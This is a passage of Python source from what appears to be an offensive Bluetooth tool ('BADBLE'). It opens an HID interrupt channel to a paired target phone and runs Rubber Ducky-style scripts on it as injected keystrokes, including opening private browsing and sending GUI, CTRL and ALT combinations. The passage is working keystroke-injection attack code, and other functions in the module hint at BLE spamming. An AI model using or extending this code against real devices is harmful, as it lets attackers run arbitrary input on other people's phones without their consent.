        "Ensure target phone is turned on, discoverable, and paired."
    )

def _send_hid_char(sock, char: str, delay_ms: int):
    if char not in _HID_KEYMAP:
        return
    mod, keycode = _HID_KEYMAP[char]
    sock.send(_hid_report(mod, keycode))
    time.sleep(delay_ms / 1000.0)
    sock.send(_hid_release())
    time.sleep(0.02)

def _send_hid_special(sock, key_name: str, modifier_mask: int = 0, delay_ms: int = 50):
    key = key_name.upper()
    if key in _HID_SPECIAL:
        mod, keycode = _HID_SPECIAL[key]
        mod |= modifier_mask
        sock.send(_hid_report(mod, keycode))
        time.sleep(delay_ms / 1000.0)
        sock.send(_hid_release())
        time.sleep(0.05)

def _send_hid_string(sock, text: str, delay_ms: int):
    for ch in text:
        _send_hid_char(sock, ch, delay_ms)

def _parse_modifier_combo(parts_upper: list) -> tuple:
    mod = 0x00
    key = ""
    for p in parts_upper:
        if p in _HID_MODS:
            mod |= _HID_MODS[p]
        else:
            key = p
    return mod, key

def _ducky_worker(mac: str, script_text: str, delay_ms: int):
    state = _conn_state.get(mac)
    if not state:
        return
    state["ducky_active"] = True
    state["progress"]     = 0

    hid_sock = None
    # Retry loop: wait up to 10s for the L2CAP interrupt socket to become ready
    # (phone may take a moment to open PSM 0x13 after pairing)
    adapter = state.get("adapter", "hci0")
    try:
        hid_sock = _get_hid_socket(mac, adapter)
        _log_ducky(mac, f"[+] ✅ L2CAP HID Socket opened → {mac} (PSM 0x13)")
        _log_ducky(mac, "[*] Real BLE HID Keystroke mode ACTIVE.")
    except Exception as e:
        _log_ducky(mac, f"[!] L2CAP HID channel NOT available: {e}")
        _log_ducky(mac, "[!] Execution aborted: Bluetooth HID socket is not connected to target device.")
        state["ducky_active"] = False
        return

    _log_ducky(mac, f"[*] Starting Ducky Execution (Delay: {delay_ms}ms)...")

    lines = [line.strip() for line in script_text.splitlines() if line.strip()]
    total = len(lines)
    if total == 0:
        _log_ducky(mac, "[!] Script is empty.")
        state["ducky_active"] = False
        if hid_sock:
            try: hid_sock.close()
            except: pass
        return

    for idx, line in enumerate(lines, 1):
        if not state["ducky_active"]:
            _log_ducky(mac, "[!] Aborted by user.")
            break

        state["progress"] = int((idx / total) * 100)
        _log_ducky(mac, f"[{idx}/{total}] → {line}")

        parts  = line.split()
        cmd    = parts[0].upper() if parts else ""
        arg    = line.split(" ", 1)[1] if len(parts) > 1 else ""

        try:
            if cmd == "REM":
                continue

            elif cmd == "DELAY":
                ms = int(arg) if arg.isdigit() else 500
                time.sleep(ms / 1000.0)

            elif cmd == "PRIVATE_BROWSER":
                # Ctrl + Shift + N
                mod = _HID_MODS["CTRL"] | _HID_MODS["SHIFT"]
                _send_hid_special(hid_sock, "N", mod, delay_ms)

            elif cmd in ("STRING", "TYPE"):
                _send_hid_string(hid_sock, arg, delay_ms)
                time.sleep(delay_ms / 1000.0)

            elif cmd in ("ENTER", "RETURN"):
                _send_hid_special(hid_sock, "ENTER", 0, delay_ms)

            elif cmd in ("ESC", "ESCAPE"):
                _send_hid_special(hid_sock, "ESCAPE", 0, delay_ms)

            elif cmd == "BACKSPACE":
                _send_hid_special(hid_sock, "BACKSPACE", 0, delay_ms)

            elif cmd == "TAB":
                _send_hid_special(hid_sock, "TAB", 0, delay_ms)

            elif cmd in ("GUI", "WINDOWS", "SUPER"):
                mod = _HID_MODS["GUI"]
                key_parts = arg.upper().split()
                for kp in (key_parts or ["SPACE"]):
                    _send_hid_special(hid_sock, kp, mod, delay_ms)

            elif cmd == "CTRL":
                mod = _HID_MODS["CTRL"]
                _send_hid_special(hid_sock, arg.upper(), mod, delay_ms)

            elif cmd == "ALT":
                mod = _HID_MODS["ALT"]
                _send_hid_special(hid_sock, arg.upper(), mod, delay_ms)

            elif cmd == "SHIFT":
                mod = _HID_MODS["SHIFT"]
                _send_hid_special(hid_sock, arg.upper(), mod, delay_ms)

            else:
                all_parts = [p.upper() for p in parts]
                mod, key = _parse_modifier_combo(all_parts)
                if key:
                    _send_hid_special(hid_sock, key, mod, delay_ms)

        except Exception as e:
            _log_ducky(mac, f"[!] Line error: {e}")

        time.sleep(0.05)

    if hid_sock:
        try: hid_sock.close()
        except: pass

    state["ducky_active"] = False
    _log_ducky(mac, "[+] ✅ BADBLE DUCKY PAYLOAD EXECUTION COMPLETED!")

def run_ducky_script(mac: str, script_text: str, delay_ms: int = 50, adapter: str = "hci0") -> dict:
    if mac not in _conn_state:
        _conn_state[mac] = {
            "active": True, "status": "CONNECTED", "log": [], "pin_req": False,
            "ducky_active": False, "ducky_log": [], "progress": 0, "adapter": adapter
        }
    else:
        _conn_state[mac]["adapter"] = adapter
    t = threading.Thread(target=_ducky_worker, args=(mac, script_text, delay_ms), daemon=True)
    t.start()
    return {"status": "started", "mac": mac, "adapter": adapter}

def stop_ducky_script(mac: str) -> dict:
    if mac in _conn_state:
        _conn_state[mac]["ducky_active"] = False
    return {"status": "stopped"}

def get_conn_status(mac: str) -> dict:
    if mac in _conn_state:
        return _conn_state[mac]
    return {"status": "IDLE", "log": [], "ducky_log": [], "progress": 0, "pin_req": False}

def get_devices():
    """Return device list enriched with live connection status from _conn_state."""
    devs = list(_state["devices"])
    for d in devs:
        mac = d.get("mac", "").upper()
        cs  = _conn_state.get(mac, {})
        d["conn_status"] = cs.get("status", "IDLE") if cs else "IDLE"
        d["ducky_active"] = bool(cs.get("ducky_active", False))
    return devs

def get_state():        return _state
def is_scanning():      return _state["scanning"]
def is_spamming():      return _state["spamming"]
def packets_sent():     return _state["packets_sent"]

